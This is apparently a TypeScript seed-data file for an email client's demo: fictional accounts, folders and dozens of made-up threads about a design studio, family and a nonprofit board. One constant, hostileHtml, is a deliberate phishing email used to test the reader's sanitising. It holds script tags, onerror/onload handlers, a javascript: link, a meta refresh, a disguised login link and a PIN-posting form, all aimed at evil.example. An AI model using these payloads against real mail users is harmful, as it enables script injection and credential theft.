// Made-up mail for the in-browser demo. Never part of a production bundle.
import type { Account, ActionItem, Address, AppSettings, Category, Folder, FolderRole, ServerSettings } from "./types";

export const ME = "Mara Lindqvist";
const person = (name: string, email: string): Address => ({ name, email });

const server = (provider: string, username: string, host: string, auth: ServerSettings["auth"]): ServerSettings => ({
  provider, username, auth, hint: null, helpUrl: null,
  imap: { host: `imap.${host}`, port: 993, security: "tls" },
  smtp: { host: `smtp.${host}`, port: 465, security: "tls" },
});

export function demoAccounts(now: number): Account[] {
  return [
    {
      id: 1, email: "mara@lindqvist.studio", displayName: ME, color: "#2a8f86",
      signature: "Mara Lindqvist\nLindqvist Studio, Gothenburg", auth: "password",
      server: server("fastmail", "mara@lindqvist.studio", "fastmail.com", ["password"]),
      status: "idle", lastError: null, lastSync: now - 90,
    },
    {
      id: 2, email: "mara.lindqvist@gmail.com", displayName: ME, color: "#c0713a", signature: "Mara", auth: "oauth",
      server: server("gmail", "mara.lindqvist@gmail.com", "gmail.com", ["oauth", "password"]),
      status: "idle", lastError: null, lastSync: now - 140,
    },
    {
      id: 3, email: "mara@harborworks.org", displayName: ME, color: "#6673c4",
      signature: "Mara Lindqvist\nBoard member, Harbor Works", auth: "password",
      server: server("imap", "mara@harborworks.org", "harborworks.org", ["password"]),
      status: "auth", lastError: "The server no longer accepts this password.", lastSync: now - 5 * 3600,
    },
  ];
}

export function demoFolders(): Folder[] {
  const roles: [FolderRole, string][] = [
    ["inbox", "Inbox"], ["sent", "Sent"], ["drafts", "Drafts"], ["archive", "Archive"], ["spam", "Spam"], ["trash", "Trash"],
  ];
  const extra: Record<number, string[]> = { 1: ["Norrsken", "Receipts"], 2: ["Travel"], 3: ["Grant 2026"] };
  return [1, 2, 3].flatMap((accountId) =>
    [...roles, ...extra[accountId].map((name): [FolderRole, string] => ["other", name])].map(([role, name], i) => ({
      // As Gmail calls it.
      id: accountId * 100 + i + 1, accountId, name: accountId === 2 && role === "sent" ? "Sent Mail" : name, path: name, role, unread: 0, total: 0,
    })),
  );
}

export const DEFAULT_APP_SETTINGS: AppSettings = { theme: "system", undoSendSeconds: 10, loadRemoteImages: false, notifications: true, notificationSound: true, launchAtLogin: false, startHidden: false };

export const P = {
  me1: person(ME, "mara@lindqvist.studio"),
  me2: person(ME, "mara.lindqvist@gmail.com"),
  me3: person(ME, "mara@harborworks.org"),
  jonas: person("Jonas Ek", "jonas.ek@norrsken-energy.se"),
  priya: person("Priya Raman", "priya@norrsken-energy.se"),
  tove: person("Tove Halvorsen", "tove@halvorsenprint.no"),
  daniel: person("Daniel Osei", "daniel.osei@harborworks.org"),
  ines: person("Inês Carvalho", "ines@harborworks.org"),
  mamma: person("Eva Lindqvist", "eva.lindqvist@telia.example"),
  olle: person("Olle Lindqvist", "olle.lindqvist@gmail.com"),
  sam: person("Sam Whitlock", "sam@whitlock-type.com"),
  freya: person("Freya Nord", "freya@lindqvist.studio"),
  accounts: person("Norrsken Accounts", "ap@norrsken-energy.se"),
  board: person("Harbor Works Board", "board@harborworks.org"),
  yusuf: person("Yusuf Demir", "yusuf.demir@gmail.com"),
  clinic: person("Vasa Tandvård", "bokning@vasatandvard.example"),
};

export interface SeedMessage {
  from: Address; to?: Address[]; cc?: Address[]; replyTo?: Address[];
  /** Hours before now. */
  ago: number;
  text: string; html?: string; remoteImages?: number; unsubscribe?: string;
  files?: [name: string, mime: string, size: number, inline?: boolean][];
}
export interface Seed {
  account: 1 | 2 | 3; subject: string; messages: SeedMessage[];
  /** Folder name; the inbox when left out. */
  folder?: string;
  category?: Category; gist?: string; unread?: boolean; starred?: boolean; snoozeHours?: number;
  summary?: { points: string[]; actions?: ActionItem[]; stale?: boolean };
}

const newsletterHtml = `
<div style="background:#f3efe6;padding:24px 0;font-family:Georgia,serif;color:#2b2620">
 <table align="center" width="560" cellpadding="0" cellspacing="0" style="background:#fff;margin:0 auto">
  <tr><td style="padding:28px 32px 8px"><p style="margin:0;font:12px Helvetica,sans-serif;color:#8a7f70">Issue 214</p>
   <h1 style="margin:4px 0 0;font-size:30px;font-weight:400">The Margin Notes</h1></td></tr>
  <tr><td style="padding:12px 32px"><img data-remote-src="https://img.marginnotes.example/214/press.jpg" width="496" height="220" alt="A letterpress studio in Porto"></td></tr>
  <tr><td style="padding:4px 32px 12px;font-size:16px;line-height:1.6">
   <h2 style="font-size:20px;font-weight:400">A press that refuses to retire</h2>
   <p>The Heidelberg in Marta Faria's workshop was built in 1954 and still runs six days a week. We spent a morning with her to ask what it takes to keep it going.</p>
   <p><a href="https://marginnotes.example/214/press">Read the visit</a></p>
   <img data-remote-src="https://img.marginnotes.example/214/type.jpg" width="496" height="160" alt="Drawers of wood type">
   <h2 style="font-size:20px;font-weight:400">Three typefaces for long reading</h2>
   <p>Two revivals and one newcomer, set at 10 point and tested on paper before screen.</p>
   <p><a href="https://links.marginnotes.example/c/8812?u=mara">marginnotes.example/reading</a></p>
  </td></tr>
  <tr><td style="padding:16px 32px 28px;font:12px Helvetica,sans-serif;color:#8a7f70">You get this because you signed up in 2023.
   <a href="https://marginnotes.example/unsubscribe?u=mara" style="color:#8a7f70">Unsubscribe</a>
   <img data-remote-src="https://track.marginnotes.example/o.gif?u=mara" width="1" height="1" alt=""></td></tr>
 </table></div>`;

// The core would strip all of this. The reader has to hold up when it does not.
const hostileHtml = `
<base href="https://evil.example/">
<meta http-equiv="refresh" content="0;url=https://evil.example/refresh">
<style>@import url("https://evil.example/x.css"); body { background: url("https://evil.example/bg.png"); font-family: Arial }</style>
<script>window.top.__pwned = "script"; parent.document.title = "pwned"; top.location = "https://evil.example/script";</script>
<h2>Your account is on hold</h2>
<p>We could not confirm your details. To avoid closure, sign in within 24 hours.</p>
<img src="x" onerror="window.top.__pwned = 'onerror'" alt="">
<img src="https://evil.example/pixel.gif" alt="" width="1" height="1">
<svg width="1" height="1" onload="window.top.__pwned = 'svg'"></svg>
<p><a id="mismatch" href="https://login.evil.example/verify?id=mara">https://www.harborbank.com/security</a></p>
<p><a id="js" href="javascript:window.top.__pwned='href'">Run the check</a></p>
<p><a id="top" target="_top" href="https://evil.example/top">Continue</a></p>
<form action="https://evil.example/post" method="post"><input name="pin" value="1234"><button id="submit">Confirm</button></form>
<iframe src="https://evil.example/frame"></iframe>`;

const orderHtml = `
<div style="font-family:Helvetica,Arial,sans-serif;color:#222;max-width:560px">
 <h2 style="font-size:18px">Order 40-22871 has shipped</h2>
 <p>It left our warehouse in Borås this morning. Expect it in two working days.</p>
 <table width="100%" cellpadding="8" style="border-collapse:collapse;font-size:14px">
  <tr style="background:#f2f2f2"><th align="left">Item</th><th align="right">Qty</th><th align="right">Price</th></tr>
  <tr><td style="border-bottom:1px solid #ddd">Munken Pure 120 g, 700 x 1000</td><td align="right" style="border-bottom:1px solid #ddd">250</td><td align="right" style="border-bottom:1px solid #ddd">1 240 kr</td></tr>
  <tr><td style="border-bottom:1px solid #ddd">Bookbinding thread, linen 18/3</td><td align="right" style="border-bottom:1px solid #ddd">2</td><td align="right" style="border-bottom:1px solid #ddd">178 kr</td></tr>
  <tr><td><b>Total</b></td><td></td><td align="right"><b>1 418 kr</b></td></tr>
 </table>
 <p><a href="https://papperslagret.example/track/40-22871">Track the parcel</a> or write to <a href="mailto:order@papperslagret.example?subject=40-22871">order@papperslagret.example</a></p>
</div>`;

export const LOGO_CID = "norrsken-logo@demo";
export const LOGO_SVG = `<svg xmlns="http://www.w3.org/2000/svg" width="220" height="48"><rect width="220" height="48" fill="#12343b"/><path d="M16 34 30 12l14 22z" fill="#f2c14e"/><text x="56" y="31" font-family="Helvetica" font-size="18" fill="#fff">Norrsken Energy</text></svg>`;

const invoiceHtml = `
<div style="font-family:Helvetica,Arial,sans-serif;color:#222"><img src="cid:${LOGO_CID}" alt="Norrsken Energy" width="220" height="48">
<p>Hi Mara,</p><p>Invoice 2026-118 is approved and will be paid on the 30th. The remittance note is attached.</p>
<p>Please use cost centre <b>4410</b> on the next one, the old code closes at year end.</p><p>Regards,<br>Accounts payable</p></div>`;

const D = 24;
export const SEEDS: Seed[] = [
  {
    account: 1, subject: "Homepage concept, round two", category: "important", unread: true, starred: true,
    gist: "Jonas prefers direction B and wants the tariff table above the fold by Tuesday.",
    summary: {
      points: [
        "Direction B is preferred. The board found A too close to the old site.",
        "The tariff table should move above the fold on mobile.",
        "Priya will send final tariff numbers on Monday.",
      ],
      actions: [
        { text: "Send a revised B with the tariff table higher up", owner: "Mara", due: "Tuesday" },
        { text: "Share the final tariff numbers", owner: "Priya", due: "Monday" },
      ],
    },
    messages: [
      { from: P.me1, to: [P.jonas], cc: [P.priya], ago: 52, text: "Hi Jonas,\n\nBoth homepage directions are in the shared folder. A stays close to your current structure, B leads with live output from the wind farms.\n\nI would go with B. It says what you do in one glance, and it leaves room for the tariff table.\n\nMara", files: [["norrsken-home-r2.pdf", "application/pdf", 4_812_000]] },
      { from: P.priya, to: [P.me1], cc: [P.jonas], ago: 29, text: "Thanks Mara, these look great.\n\nOne worry on B: most of our traffic is on phones, and people come for the tariffs. Can they see the prices without scrolling?\n\nPriya" },
      { from: P.jonas, to: [P.me1], cc: [P.priya, P.freya, P.me2], ago: 0.4, text: "Hi Mara,\n\nWe showed both to the board this morning. B it is. They felt A was too close to what we have.\n\nTwo things before we sign off:\n\n1. Move the tariff table above the fold on mobile. Priya is right that people come for it.\n2. Drop the third photo, it is the old turbine model.\n\nCould you send a revised version by Tuesday? Priya will have the final tariff numbers on Monday.\n\nJonas\n\nOn Tue, Mara Lindqvist wrote:\n> Both homepage directions are in the shared folder. A stays close to your\n> current structure, B leads with live output from the wind farms.\n>\n> I would go with B.", files: [["board-notes.docx", "application/vnd.openxmlformats-officedocument.wordprocessingml.document", 38_400], ["turbine-v3.jpg", "image/jpeg", 2_214_000]] },
    ],
  },
  {
    account: 3, subject: "Agenda for the January board meeting", category: "important", unread: true,
    gist: "Daniel needs agenda items by Friday and asks you to present the grant budget.",
    messages: [
      { from: P.daniel, to: [P.board, P.me3], cc: [P.ines, P.me1], replyTo: [P.board], ago: 1.6, text: "Hi all,\n\nThe next board meeting is on 14 January at 17:30, in the boathouse. Please reply to the list with agenda items by Friday.\n\nMara, could you take ten minutes on the grant budget? Inês has the latest sheet.\n\nDaniel" },
    ],
  },
  {
    account: 1, subject: "Paper samples are ready", category: "personal", unread: true,
    messages: [
      { from: P.tove, to: [P.me1], ago: 2.3, text: "Hei Mara,\n\nThe three stocks you asked for are cut and ready. I printed your cover on each so you can compare the blacks.\n\nShall I post them, or do you want to come by on Thursday? The press is free after two.\n\nTove\nhttps://halvorsenprint.no/visit", files: [["cover-proof.pdf", "application/pdf", 1_180_000]] },
    ],
  },
  {
    account: 2, subject: "Christmas at the cabin", category: "personal", unread: true, starred: true,
    gist: "Eva asks who brings what and whether you arrive on the 23rd.",
    messages: [
      { from: P.mamma, to: [P.me2, P.olle], ago: 30, text: "Dear both,\n\nThe road is clear and the stove works again. Are you coming on the 23rd or the 24th? Olle, please bring the big pot.\n\nHugs, Mamma" },
      { from: P.olle, to: [P.mamma, P.me2], ago: 27, text: "24th for us, the kids have a concert on the 23rd. Pot is already in the car." },
      { from: P.mamma, to: [P.me2], cc: [P.olle], ago: 3.1, text: "Lovely. Mara, will you take the ham this year? And tell me if you arrive on the 23rd, then I heat the small house." },
    ],
  },
  {
    account: 2, subject: "Issue 214: a press that refuses to retire", category: "newsletters", unread: true,
    messages: [
      { from: person("The Margin Notes", "hello@marginnotes.example"), to: [P.me2], ago: 4, text: "Issue 214. A press that refuses to retire.", html: newsletterHtml, remoteImages: 3, unsubscribe: "https://marginnotes.example/unsubscribe?u=mara" },
    ],
  },
  {
    account: 2, subject: "Action needed: your account is on hold", unread: true,
    messages: [
      { from: person("Harbor Bank Security", "notice@harbor-bank-alerts.example"), to: [P.me2], ago: 5.2, text: "Your account is on hold. Sign in within 24 hours.", html: hostileHtml },
    ],
  },
  {
    account: 1, subject: "Invoice 2026-118 approved", category: "updates",
    messages: [
      { from: P.accounts, to: [P.me1], cc: [P.jonas], ago: 6.5, text: "Hi Mara,\n\nInvoice 2026-118 is approved and will be paid on the 30th. The remittance note is attached.\n\nPlease use cost centre 4410 on the next one.\n\nAccounts payable", html: invoiceHtml, files: [["logo.svg", "image/svg+xml", 412, true], ["remittance-2026-118.pdf", "application/pdf", 88_300]] },
    ],
  },
  {
    account: 1, subject: "Order 40-22871 has shipped", category: "updates",
    messages: [
      { from: person("Papperslagret", "order@papperslagret.example"), to: [P.me1], ago: 8, text: "Order 40-22871 has shipped. Expect it in two working days.", html: orderHtml, unsubscribe: "mailto:unsubscribe@papperslagret.example?subject=Unsubscribe" },
    ],
  },
  {
    account: 1, subject: "Specimen book: pricing and paper", category: "important", unread: true,
    gist: "Sam can start in February and needs a paper choice before the 10th.",
    summary: { stale: true, points: ["Sam quotes 42 000 kr for 500 copies.", "Work can start in February."], actions: [{ text: "Choose the paper stock", owner: "Mara", due: "10 January" }] },
    messages: [
      { from: P.sam, to: [P.me1], ago: 75, text: "Hi Mara,\n\nFor 500 copies, thread sewn, two colours, I get to 42 000 kr plus shipping. I could start in the first week of February.\n\nSam" },
      { from: P.me1, to: [P.sam], ago: 70, text: "Hi Sam,\n\nThat works for me. What do you need from my side, and by when?\n\nMara" },
      { from: P.sam, to: [P.me1], ago: 26, text: "Mostly the paper. If you decide before 10 January I can order with my next batch and save you the small-order fee.\n\nThe type files can wait until the end of the month.\n\nSam" },
      { from: P.sam, to: [P.me1], ago: 9, text: "One more thought: with the Munken you may want a slightly heavier weight for the captions. I attached a test.", files: [["caption-weights.pdf", "application/pdf", 640_000]] },
    ],
  },
  {
    account: 1, subject: "Lunch on Thursday?", category: "personal",
    messages: [
      { from: P.freya, to: [P.me1], ago: 10.5, text: "The new place by the canal finally opened. Thursday at twelve?\n\nAlso, I moved the icon exports to the shared drive." },
    ],
  },
  {
    account: 2, subject: "Your night train to Berlin", category: "updates", starred: true,
    messages: [
      { from: person("Nordic Rail", "tickets@nordicrail.example"), to: [P.me2], ago: 13, text: "Booking NR-7Q4K2\n\nGothenburg C 18:42, Friday 16 January\nBerlin Hbf 08:51, Saturday 17 January\n\nCoach 23, berth 41. Bring this ticket and a photo ID.", files: [["ticket-NR-7Q4K2.pdf", "application/pdf", 212_000]], unsubscribe: "https://nordicrail.example/preferences" },
    ],
  },
  {
    account: 3, subject: "Grant report draft", category: "important",
    messages: [
      { from: P.ines, to: [P.me3], cc: [P.daniel], ago: 21, text: "Hi Mara,\n\nThe draft is in the shared folder. The budget section still needs your numbers for the workshop series, and I marked two places where the tone feels stiff.\n\nThe deadline is 20 January, but I would like to send it a week early.\n\nInês", files: [["grant-report-v3.docx", "application/vnd.openxmlformats-officedocument.wordprocessingml.document", 184_000]] },
      { from: P.daniel, to: [P.ines, P.me3], ago: 18, text: "Read it on the ferry. Strong opening. I would cut page four in half." },
    ],
  },
  { account: 2, subject: "Winter sale starts now", category: "promotions", messages: [{ from: person("Fjell & Form", "news@fjellform.example"), to: [P.me2], ago: 19, text: "Up to 40 percent off wool, boots and lamps until Sunday.", unsubscribe: "https://fjellform.example/u/22" }] },
  { account: 2, subject: "Climbing on Sunday", category: "personal", messages: [
    { from: P.yusuf, to: [P.me2], ago: 34, text: "Hall opens at ten. I booked the beginner slot for my cousin, want to join us?" },
    { from: P.me2, to: [P.yusuf], ago: 33, text: "Yes, count me in. I'll bring the spare harness." },
    { from: P.yusuf, to: [P.me2], ago: 22, text: "Perfect. See you by the entrance at 9:50." },
  ] },
  { account: 1, subject: "Reminder: check-up on 8 January", messages: [{ from: P.clinic, to: [P.me1], ago: 25, text: "Welcome to your check-up on Friday 8 January at 08:20. Rebook at least 24 hours ahead if the time does not suit you." }] },

  // Other places
  { account: 1, folder: "Sent", subject: "Contract for the icon set", messages: [{ from: P.me1, to: [P.freya], ago: 31, text: "Hi Freya,\n\nThe contract is attached. Same terms as last time, with the longer usage period we talked about.\n\nMara", files: [["contract-icons.pdf", "application/pdf", 96_000]] }] },
  { account: 1, folder: "Sent", subject: "Quote for the exhibition signs", messages: [{ from: P.me1, to: [person("Klara Berg", "klara@stadsmuseet.example")], ago: 98, text: "Hi Klara,\n\nHere is the quote for the twelve signs. It includes one round of changes and delivery to the museum.\n\nMara", files: [["quote-signs.pdf", "application/pdf", 71_000]] }] },
  { account: 2, folder: "Sent", subject: "Photos from the lake", messages: [{ from: P.me2, to: [P.mamma], ago: 210, text: "Here are the ones that turned out well. The third is my favourite.", files: [["lake-03.jpg", "image/jpeg", 3_400_000]] }] },
  { account: 1, folder: "Norrsken", subject: "Brand colours for the annual report", messages: [{ from: P.priya, to: [P.me1], ago: 170, text: "Hi Mara,\n\nPlease use the darker blue for charts. The yellow is only for headings.\n\nPriya" }] },
  { account: 1, folder: "Norrsken", subject: "Photo rights for the wind farm set", messages: [{ from: P.jonas, to: [P.me1], ago: 260, text: "We own all of them, so use whichever you like. Credit is not needed." }] },
  { account: 1, folder: "Receipts", subject: "Receipt for your font licence", messages: [{ from: person("Whitlock Type", "receipts@whitlock-type.com"), to: [P.me1], ago: 300, text: "Thank you for your order. Desktop licence, 5 seats: 2 450 kr.", files: [["receipt-5521.pdf", "application/pdf", 42_000]] }] },
  { account: 2, folder: "Travel", subject: "Your stay in Porto", messages: [{ from: person("Casa do Rio", "stay@casadorio.example"), to: [P.me2], ago: 700, text: "We look forward to welcoming you on 3 March. Check-in is from 15:00." }] },
  { account: 3, folder: "Grant 2026", subject: "Letter of support from the city", messages: [{ from: P.ines, to: [P.me3], ago: 410, text: "Signed and scanned. I put a copy in the folder.", files: [["letter.pdf", "application/pdf", 310_000]] }] },
  { account: 2, folder: "Spam", subject: "You have won a cruise", unread: true, messages: [{ from: person("Prize Desk", "win@prize-desk.example"), to: [P.me2], ago: 40, text: "Claim your prize within 48 hours." }] },
  { account: 1, folder: "Spam", subject: "SEO for your website", messages: [{ from: person("Growth Team", "team@rank-fast.example"), to: [P.me1], ago: 60, text: "Dear website owner, we noticed that your site is not on page one." }] },
  { account: 2, folder: "Trash", subject: "Your parcel locker code expired", messages: [{ from: person("Parcel Point", "no-reply@parcelpoint.example"), to: [P.me2], ago: 120, text: "The parcel has been returned to the sender." }] },
  { account: 1, subject: "Renew the studio insurance", snoozeHours: 41, category: "updates", messages: [{ from: person("Trygg Företag", "service@tryggforetag.example"), to: [P.me1], ago: 140, text: "Your business insurance ends on 31 January. Renew it online or call us." }] },
  { account: 3, subject: "Volunteer schedule for spring", snoozeHours: 90, messages: [{ from: P.ines, to: [P.me3], ago: 130, text: "Could you check the dates in April? I want to send it out after the holidays." }] },
];

type Row = [account: 1 | 2 | 3, from: string, email: string, subject: string, text: string, category?: Category, flags?: string];
/** Short single messages, newest first, spread over the past weeks. */
const ROWS: Row[] = [
  [1, "Freya Nord", "freya@lindqvist.studio", "Icon exports", "All 48 icons are exported in three sizes. The calendar one still looks heavy next to the others, so I redrew it.", "personal", "u"],
  [2, "City Library", "loans@citylibrary.example", "Two loans are due on Monday", "Renew them online or return them to any branch.", "updates"],
  [1, "Klara Berg", "klara@stadsmuseet.example", "Re: Quote for the exhibition signs", "The quote is approved. Can we meet at the museum next week to look at the walls?", "important", "s"],
  [2, "Kvarter Coffee", "club@kvartercoffee.example", "This month: a washed Ethiopian", "Notes of apricot and black tea. Your bag ships on Wednesday.", "promotions"],
  [3, "Daniel Osei", "daniel.osei@harborworks.org", "Boathouse keys", "I left the spare set with the café next door. Ask for Marit.", "personal"],
  [1, "Repo Alerts", "alerts@coderepo.example", "Build passed on studio-site", "All 214 checks passed in 3 minutes.", "updates"],
  [1, "Repo Alerts", "alerts@coderepo.example", "Build failed on studio-site", "One check failed: image sizes. Open the log for details.", "updates", "u"],
  [2, "Olle Lindqvist", "olle.lindqvist@gmail.com", "Gift for Mamma", "I was thinking about the weaving course she mentioned. Split it?", "personal"],
  [2, "Slow Web Weekly", "editor@slowweb.example", "Pages that load without asking", "Five small sites that do one thing and do it well.", "newsletters"],
  [1, "Bokio Reports", "reports@bokio.example", "Your November summary", "Income 84 200 kr, expenses 31 050 kr. VAT is due on 12 January.", "updates", "a"],
  [1, "Henrik Dahl", "henrik@dahlfoto.example", "Portrait session dates", "I have the 12th and the 19th open, both mornings. The light is best before eleven.", "important"],
  [2, "Yusuf Demir", "yusuf.demir@gmail.com", "Recipe from Saturday", "As promised. Double the garlic, whatever my mother says.", "personal", "a"],
  [2, "Hemnet Watch", "watch@homes.example", "Three new flats in Majorna", "Two rooms, 54 m², balcony to the south.", "updates"],
  [3, "Marit Solberg", "marit@bryggekafe.example", "Coffee for the open day", "We can lend you the big urn and forty cups. Just bring them back clean.", "personal"],
  [1, "Design Friday", "hi@designfriday.example", "Grids are a conversation", "Why the best layouts break their own rules twice.", "newsletters", "u"],
  [1, "Lena Åberg", "lena.aberg@forlagetnord.example", "Cover for the spring novel", "The author loved the second sketch. Could the bird be a little smaller?", "important"],
  [2, "Vinyl Cellar", "shop@vinylcellar.example", "Back in stock", "The record on your wish list is back in stock.", "promotions"],
  [2, "Streaming Plus", "info@streamingplus.example", "Your plan renews on 2 January", "You will be charged 129 kr. Change or cancel at any time.", "updates"],
  [1, "Tove Halvorsen", "tove@halvorsenprint.no", "Holiday hours", "We close on the 22nd and open again on 5 January."],
  [1, "Nils Fors", "nils@forsbygg.example", "New shelves for the studio", "Measured twice. They fit, but the socket has to move ten centimetres.", undefined, "a"],
  [3, "Inês Carvalho", "ines@harborworks.org", "Thank you note to donors", "Short and warm, please. Names are in the sheet."],
  [2, "Bike Kitchen", "hej@bikekitchen.example", "Your brakes are done", "Pick it up any day before six. The total is 380 kr."],
  [1, "Conference Desk", "speakers@typedays.example", "Speaker details for Type Days", "Please send a short bio and a portrait by the 15th.", "important"],
  [2, "Maps Timeline", "noreply@maps.example", "Your year in places", "You visited 14 cities and walked 1 120 km."],
  [1, "Adele Moreau", "adele@moreau-studio.example", "Working together in spring?", "We have a signage project in Lyon and your museum work came up. Are you free in April?", "important"],
  [2, "Garden Society", "post@gardensociety.example", "Seed swap in February", "Bring what you have, take what you need.", "newsletters"],
  [1, "Domain Registry", "billing@registry.example", "lindqvist.studio renews soon", "Your domain renews automatically on 28 January.", "updates"],
  [2, "Eva Lindqvist", "eva.lindqvist@telia.example", "Grandpa's letters", "I found a whole box in the attic. Some are from 1951. You have to see the handwriting.", "personal", "sa"],
  [3, "City Permits", "permits@city.example", "Permit for the open day", "Your application has been approved. Conditions are attached.", undefined, "a"],
  [1, "Freya Nord", "freya@lindqvist.studio", "Colour check on the big screen", "The green looks grey on the left monitor. I think it needs calibration."],
  [2, "Outdoor Club", "info@outdoorclub.example", "Cabin weekend sign-up", "Twelve places, first come first served."],
  [1, "Print Quarterly", "subs@printquarterly.example", "The winter issue is out", "Woodcuts, a long interview and a fold-out map.", "newsletters"],
  [1, "Jonas Ek", "jonas.ek@norrsken-energy.se", "Access to the photo archive", "You should have a login by now. Tell me if it does not work."],
  [2, "Neighbourhood Group", "board@brf-solsidan.example", "Laundry room closed on Tuesday", "The machines are being replaced. We expect to open again at 16:00."],
  [2, "Phone Company", "bill@telecom.example", "Your bill for December", "249 kr, due on 31 December."],
  [1, "Priya Raman", "priya@norrsken-energy.se", "Welcome pack", "The mugs arrived. Yours has a slightly crooked logo, which I find charming.", "personal"],
  [1, "Museum Shop", "shop@stadsmuseet.example", "Restock of your postcards", "They sold out in two weeks. Could we order 300 more?", "important", "u"],
  [2, "Flight Deals", "deals@flightdeals.example", "Lisbon from 640 kr", "Travel between January and March.", "promotions"],
  [3, "Daniel Osei", "daniel.osei@harborworks.org", "Photos from the summer camp", "Pick five for the annual report. I like the one with the canoes.", undefined, "a"],
  [2, "Photo Backup", "status@photobackup.example", "Backup complete", "1 284 new photos are safe."],
  [1, "Ravi Menon", "ravi@menonresearch.example", "Survey layout question", "Do you have ten minutes this week? The matrix question breaks on small screens."],
  [2, "Yoga House", "studio@yogahouse.example", "New schedule from January", "Early classes move to 6:45.", "newsletters"],
  [1, "Tax Agency", "noreply@tax.example", "A new document in your inbox", "Log in to read it. We never ask for details by email.", "updates"],
  [1, "Sam Whitlock", "sam@whitlock-type.com", "Beta of the new italic", "Break it, please. Kerning around the f is still rough.", undefined, "a"],
  [2, "Concert Hall", "tickets@concerthall.example", "Seats for the spring season", "Members can book from Monday at ten.", "promotions"],
  [3, "Harbor Works", "news@harborworks.org", "Monthly update", "Forty new members, one new boat and a leaking roof.", "newsletters"],
  [1, "Lena Åberg", "lena.aberg@forlagetnord.example", "Royalty statement", "The statement for the autumn titles is attached.", undefined, "a"],
  [2, "Olle Lindqvist", "olle.lindqvist@gmail.com", "Old bike", "Do you still want the blue one? Otherwise it goes to a colleague."],
  [1, "Print Fair", "hello@printfair.example", "Table 14 is yours", "Set-up is from eight. Tables are 180 by 80 cm.", "updates"],
  [2, "Language Café", "hej@sprakcafe.example", "Portuguese on Tuesdays", "Beginners at six, everyone else at seven."],
  [1, "Henrik Dahl", "henrik@dahlfoto.example", "Selects from the workshop", "Marked my favourites with a star. Tell me which ones to retouch.", "personal", "a"],
  [2, "Recipe Box", "weekly@recipebox.example", "Soups for dark evenings", "Seven soups, none of them boring.", "newsletters"],
  [1, "Klara Berg", "klara@stadsmuseet.example", "Wall measurements", "The long wall is 7.4 metres, and the socket is in the worst possible place."],
];

for (const [i, [account, name, email, subject, text, category, flags = ""]] of ROWS.entries()) {
  SEEDS.push({
    account, subject, category, unread: flags.includes("u"), starred: flags.includes("s"),
    folder: i % 9 === 8 ? "Archive" : undefined,
    messages: [{
      from: person(name, email), to: [account === 1 ? P.me1 : account === 2 ? P.me2 : P.me3], ago: 28 + i * 9 + (i * i) / 6, text,
      files: flags.includes("a") ? [["attachment.pdf", "application/pdf", 120_000 + i * 7000]] : undefined,
      unsubscribe: category === "newsletters" || category === "promotions" ? `https://${email.split("@")[1]}/unsubscribe` : undefined,
    }],
  });
}

// A long exchange, for collapsed messages in the reader.
SEEDS.push({
  account: 1, subject: "Type Days: workshop room", category: "updates",
  messages: Array.from({ length: 9 }, (_, i) => ({
    from: i % 2 ? P.me1 : person("Conference Desk", "speakers@typedays.example"),
    to: [i % 2 ? person("Conference Desk", "speakers@typedays.example") : P.me1],
    ago: 6 * D - i * 5,
    text: [
      "Would the small room do for your workshop? It seats twenty.",
      "Twenty is fine if the tables can be moved.",
      "They can. Do you need a projector?",
      "Yes, and a wall we can pin things on.",
      "Both are there. What about materials?",
      "I bring the type, you bring the paper.",
      "Deal. A3 or A4?",
      "A3, please. Uncoated if possible.",
      "Done. The room is yours from nine.",
    ][i],
  })),
});
